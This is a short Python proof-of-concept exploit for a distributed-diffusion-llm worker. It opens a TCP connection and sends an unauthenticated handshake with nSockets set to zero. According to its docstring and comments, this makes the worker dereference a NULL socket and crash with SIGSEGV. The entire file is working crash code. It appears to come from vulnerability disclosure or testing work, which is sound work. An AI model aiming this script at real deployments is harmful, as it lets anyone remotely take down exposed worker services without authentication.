#!/usr/bin/env python3
"""PoC: unauthenticated nSockets=0 handshake crashes distributed-diffusion-llm worker.

Usage:
  ./ddllm worker --port 9990 &
  python3 poc_worker_nsockets0.py 9990

The worker exits with SIGSEGV (Release: -11 / 139; ASan: abort).
"""
import socket
import struct
import sys

port = int(sys.argv[1]) if len(sys.argv) > 1 else 9990
s = socket.create_connection(("127.0.0.1", port), timeout=3)
# worker handshake: uint32 nSockets, uint32 nodeIndex (both little-endian)
s.sendall(struct.pack("<II", 0, 0))   # nSockets = 0 -> empty vector, sockets[0] is NULL
s.close()
print("sent nSockets=0, nodeIndex=0 to worker on port", port)
